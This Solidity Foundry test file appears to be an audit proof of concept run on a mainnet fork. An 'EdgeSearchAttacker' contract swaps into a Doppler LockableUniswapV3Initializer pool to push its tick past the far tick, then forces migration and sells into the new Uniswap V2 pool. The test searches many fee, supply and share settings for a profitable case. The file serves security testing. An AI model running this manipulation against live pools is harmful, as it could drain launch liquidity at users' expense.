// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { IUniswapV3Factory } from "@v3-core/interfaces/IUniswapV3Factory.sol";
import { IUniswapV3Pool } from "@v3-core/interfaces/IUniswapV3Pool.sol";
import { ISwapRouter } from "@v3-periphery/interfaces/ISwapRouter.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { TopUpDistributor } from "src/TopUpDistributor.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import {
    InitData as V3InitData,
    LockableUniswapV3Initializer,
    PoolStatus as V3PoolStatus
} from "src/initializers/LockableUniswapV3Initializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { IUniswapV2Factory } from "src/interfaces/IUniswapV2Factory.sol";
import { IUniswapV2Router02 } from "src/interfaces/IUniswapV2Router02.sol";
import { UniswapV2MigratorSplit } from "src/migrators/UniswapV2MigratorSplit.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";

import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

import {
    UNISWAP_V2_FACTORY_MAINNET,
    UNISWAP_V2_ROUTER_MAINNET,
    UNISWAP_V3_FACTORY_MAINNET,
    UNISWAP_V3_ROUTER_MAINNET,
    WETH_MAINNET
} from "test/shared/Addresses.sol";

interface IERC20Minimal {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH9 is IERC20Minimal {
    function deposit() external payable;
}

interface IUniswapV2PairMinimal {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

contract EdgeSearchAttacker {
    Airlock public immutable airlock;
    address public immutable weth;
    address public immutable v3Router;
    address public immutable v2Router;

    constructor(Airlock _airlock, address _weth, address _v3Router, address _v2Router) {
        airlock = _airlock;
        weth = _weth;
        v3Router = _v3Router;
        v2Router = _v2Router;
    }

    receive() external payable { }

    function wrapETH() external payable {
        IWETH9(weth).deposit{ value: msg.value }();
    }

    function moveV3Tick(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 farTick,
        int24 tickSpacing,
        uint256 amountIn
    ) public returns (uint256 assetOut) {
        IERC20Minimal(weth).approve(v3Router, type(uint256).max);

        int24 limitTick = isToken0 ? farTick + tickSpacing : farTick - tickSpacing;

        assetOut = ISwapRouter(v3Router)
            .exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                tokenIn: weth,
                tokenOut: asset,
                fee: fee,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: TickMath.getSqrtPriceAtTick(limitTick)
            })
            );
    }

    function sellAllAssetToV2(address asset) public returns (uint256 wethOut) {
        uint256 assetBalance = IERC20Minimal(asset).balanceOf(address(this));
        IERC20Minimal(asset).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = asset;
        path[1] = weth;

        uint256 wethBefore = IERC20Minimal(weth).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(assetBalance, 0, path, address(this), block.timestamp);

        uint256 wethAfter = IERC20Minimal(weth).balanceOf(address(this));
        wethOut = wethAfter - wethBefore;
    }
}

contract V3ProfitEdgeSearchPoC is Test {
    Airlock internal airlock;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LockableUniswapV3Initializer internal initializer;
    TopUpDistributor internal topUpDistributor;
    UniswapV2MigratorSplit internal v2Migrator;

    uint256 internal constant WAD = 1e18;

    struct Scenario {
        uint24 fee;
        int24 tickSpacing;
        uint256 initialSupply;
        uint256 numTokensToSell;
        uint256 maxShareToBeSold;
        uint256 maxCapital;
        bytes32 salt;
    }

    struct SetupData {
        address asset;
        address v3Pool;
        address v2Pool;
        int24 tickBefore;
        int24 farTick;
        bool isToken0;
        uint24 fee;
        int24 tickSpacing;
    }

    struct Result {
        bool reachable;
        bool profitable;
        uint256 minimumInput;
        uint256 wethOut;
        int256 pnl;
        uint24 fee;
        int24 tickSpacing;
        uint256 initialSupply;
        uint256 maxShareToBeSold;
        int24 tickBefore;
        int24 farTick;
    }

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_MAINNET_RPC_URL"), 21_093_509);

        airlock = new Airlock(address(this));
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = new LockableUniswapV3Initializer(address(airlock), IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET));

        topUpDistributor = new TopUpDistributor(address(airlock));

        v2Migrator = new UniswapV2MigratorSplit(
            address(airlock), IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET), topUpDistributor, WETH_MAINNET
        );

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(v2Migrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        airlock.setModuleState(modules, states);
    }

    function test_searchForProfitableEdgeScenario() public {
        Result memory best;
        best.pnl = type(int256).min;

        uint256 saltCounter = 10_000;

        uint24[4] memory fees = [uint24(100), uint24(500), uint24(3000), uint24(10_000)];

        uint256[6] memory supplies = [
            uint256(0.001 ether),
            uint256(0.01 ether),
            uint256(0.1 ether),
            uint256(1 ether),
            uint256(10 ether),
            uint256(100 ether)
        ];

        uint256[8] memory shares = [
            uint256(10_000_000_000_000_000), // 1%
            uint256(50_000_000_000_000_000), // 5%
            uint256(100_000_000_000_000_000), // 10%
            uint256(230_000_000_000_000_000), // 23%
            uint256(500_000_000_000_000_000), // 50%
            uint256(900_000_000_000_000_000), // 90%
            uint256(990_000_000_000_000_000), // 99%
            uint256(999_000_000_000_000_000) // 99.9%
        ];

        for (uint256 f; f < fees.length; ++f) {
            int24 spacing = IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET).feeAmountTickSpacing(fees[f]);

            // Skip disabled fee tiers.
            if (spacing == 0) continue;

            for (uint256 s; s < supplies.length; ++s) {
                for (uint256 sh; sh < shares.length; ++sh) {
                    Scenario memory scenario = Scenario({
                        fee: fees[f],
                        tickSpacing: spacing,
                        initialSupply: supplies[s],
                        numTokensToSell: supplies[s],
                        maxShareToBeSold: shares[sh],
                        maxCapital: 20 ether,
                        salt: bytes32(saltCounter++)
                    });

                    Result memory r = _tryScenario(scenario);

                    if (r.pnl > best.pnl) {
                        best = r;
                    }

                    if (r.profitable) {
                        emit log_string("========== PROFITABLE SCENARIO FOUND ==========");
                        _logResult(r);
                        return;
                    }
                }
            }
        }

        emit log_string("========== NO PROFITABLE SCENARIO FOUND ==========");
        emit log_string("Best result observed:");
        _logResult(best);
    }

    function test_singleBestHypothesis_fee100_lowSaleShare() public {
        int24 spacing = IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET).feeAmountTickSpacing(100);
        require(spacing > 0, "fee 100 disabled");

        Scenario memory scenario = Scenario({
            fee: 100,
            tickSpacing: spacing,
            initialSupply: 1 ether,
            numTokensToSell: 1 ether,
            maxShareToBeSold: 50_000_000_000_000_000, // 5%
            maxCapital: 20 ether,
            salt: bytes32(uint256(777_777))
        });

        Result memory r = _tryScenario(scenario);
        _logResult(r);

        assertTrue(r.reachable, "scenario did not reach migration");
    }

    function _tryScenario(Scenario memory scenario) internal returns (Result memory r) {
        uint256 snap = vm.snapshotState();

        try this._runScenarioExternal(scenario) returns (Result memory out) {
            r = out;
        } catch {
            r = Result({
                reachable: false,
                profitable: false,
                minimumInput: 0,
                wethOut: 0,
                pnl: type(int256).min / 2,
                fee: scenario.fee,
                tickSpacing: scenario.tickSpacing,
                initialSupply: scenario.initialSupply,
                maxShareToBeSold: scenario.maxShareToBeSold,
                tickBefore: 0,
                farTick: 0
            });
        }

        vm.revertToState(snap);
    }

    function _runScenarioExternal(Scenario memory scenario) external returns (Result memory r) {
        require(msg.sender == address(this), "only self");

        SetupData memory d = _createPool(scenario);

        EdgeSearchAttacker attacker =
            new EdgeSearchAttacker(airlock, WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(attacker), scenario.maxCapital);
        attacker.wrapETH{ value: scenario.maxCapital }();

        (uint256 highBound, bool reachable) = _findWorkingHighOrZero(attacker, d, scenario.maxCapital);

        r.fee = scenario.fee;
        r.tickSpacing = scenario.tickSpacing;
        r.initialSupply = scenario.initialSupply;
        r.maxShareToBeSold = scenario.maxShareToBeSold;
        r.tickBefore = d.tickBefore;
        r.farTick = d.farTick;
        r.reachable = reachable;

        if (!reachable) {
            r.pnl = type(int256).min / 4;
            return r;
        }

        uint256 minimumInput = _findMinimumAmount(attacker, d, highBound);

        uint256 wethStart = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        attacker.moveV3Tick(d.asset, d.fee, d.isToken0, d.farTick, d.tickSpacing, minimumInput);

        (, int24 tickAfterMove,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

        if (d.isToken0) {
            require(tickAfterMove >= d.farTick, "tick not crossed");
        } else {
            require(tickAfterMove <= d.farTick, "tick not crossed");
        }

        airlock.migrate(d.asset);

        uint256 wethOut = attacker.sellAllAssetToV2(d.asset);
        uint256 wethEnd = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        int256 pnl = int256(wethEnd) - int256(wethStart);

        r.minimumInput = minimumInput;
        r.wethOut = wethOut;
        r.pnl = pnl;
        r.profitable = pnl > 0;
    }

    function _createPool(Scenario memory scenario) internal returns (SetupData memory d) {
        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, scenario.salt);

        int24 tickLower = -scenario.tickSpacing;
        int24 tickUpper = 0;

        CreateParams memory params = CreateParams({
            initialSupply: scenario.initialSupply,
            numTokensToSell: scenario.numTokensToSell,
            numeraire: WETH_MAINNET,
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "Profit Edge Search", "EDGE", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("Profit Edge Search", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(
                V3InitData({
                    fee: scenario.fee,
                    tickLower: tickLower,
                    tickUpper: tickUpper,
                    numPositions: 1,
                    maxShareToBeSold: scenario.maxShareToBeSold,
                    beneficiaries: new BeneficiaryData[](0)
                })
            ),
            liquidityMigrator: ILiquidityMigrator(v2Migrator),
            liquidityMigratorData: abi.encode(address(0), uint256(0)),
            integrator: address(0),
            salt: scenario.salt
        });

        (address asset, address v3Pool,,,) = airlock.create(params);
        require(asset == predictedAsset, "asset mismatch");

        address v2Pool = IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET).getPair(asset, WETH_MAINNET);
        require(v2Pool != address(0), "v2 pool not created");

        (, int24 tickBefore,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        (
            address stateAsset,
            address stateNumeraire,
            int24 storedTickLower,
            int24 storedTickUpper,,,
            V3PoolStatus status
        ) = initializer.getState(v3Pool);

        require(stateAsset == asset, "bad state asset");
        require(stateNumeraire == WETH_MAINNET, "bad state numeraire");
        require(status == V3PoolStatus.Initialized, "pool not initialized");

        bool isToken0 = asset == IUniswapV3Pool(v3Pool).token0();
        int24 farTick = isToken0 ? storedTickUpper : storedTickLower;

        d = SetupData({
            asset: asset,
            v3Pool: v3Pool,
            v2Pool: v2Pool,
            tickBefore: tickBefore,
            farTick: farTick,
            isToken0: isToken0,
            fee: scenario.fee,
            tickSpacing: scenario.tickSpacing
        });
    }

    function _findWorkingHighOrZero(
        EdgeSearchAttacker attacker,
        SetupData memory d,
        uint256 maxCapital
    ) internal returns (uint256 high, bool reachable) {
        high = 1 wei;

        for (uint256 i; i < 256; ++i) {
            if (_movesPastFarTick(attacker, d, high)) {
                return (high, true);
            }

            if (high > maxCapital / 2) {
                return (0, false);
            }

            high *= 2;
        }

        return (0, false);
    }

    function _findMinimumAmount(
        EdgeSearchAttacker attacker,
        SetupData memory d,
        uint256 highBound
    ) internal returns (uint256 minimumAmount) {
        uint256 low = 1;
        uint256 high = highBound;

        for (uint256 i; i < 160; ++i) {
            uint256 mid = (low + high) / 2;

            if (_movesPastFarTick(attacker, d, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        return high;
    }

    function _movesPastFarTick(
        EdgeSearchAttacker attacker,
        SetupData memory d,
        uint256 amountIn
    ) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        try attacker.moveV3Tick(d.asset, d.fee, d.isToken0, d.farTick, d.tickSpacing, amountIn) {
            (, int24 tickAfter,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

            vm.revertToState(snap);

            if (d.isToken0) {
                return tickAfter >= d.farTick;
            } else {
                return tickAfter <= d.farTick;
            }
        } catch {
            vm.revertToState(snap);
            return false;
        }
    }

    function _logResult(Result memory r) internal {
        emit log_named_string("reachable", r.reachable ? "YES" : "NO");
        emit log_named_string("profitable", r.profitable ? "YES" : "NO");

        emit log_named_uint("fee", r.fee);
        emit log_named_int("tickSpacing", r.tickSpacing);
        emit log_named_int("tickBefore", r.tickBefore);
        emit log_named_int("farTick", r.farTick);

        emit log_named_decimal_uint("initialSupply", r.initialSupply, 18);
        emit log_named_decimal_uint("maxShareToBeSold", r.maxShareToBeSold, 18);

        emit log_named_uint("minimumInput_raw", r.minimumInput);
        emit log_named_decimal_uint("minimumInput_WETH", r.minimumInput, 18);

        emit log_named_uint("wethOut_raw", r.wethOut);
        emit log_named_decimal_uint("wethOut_WETH", r.wethOut, 18);

        emit log_named_int("FINAL_PNL_RAW", r.pnl);

        if (r.pnl > 0) {
            emit log_named_decimal_uint("profit_WETH", uint256(r.pnl), 18);
        } else if (r.pnl < 0 && r.pnl > type(int256).min / 3) {
            emit log_named_decimal_uint("loss_WETH", uint256(-r.pnl), 18);
        }
    }
}
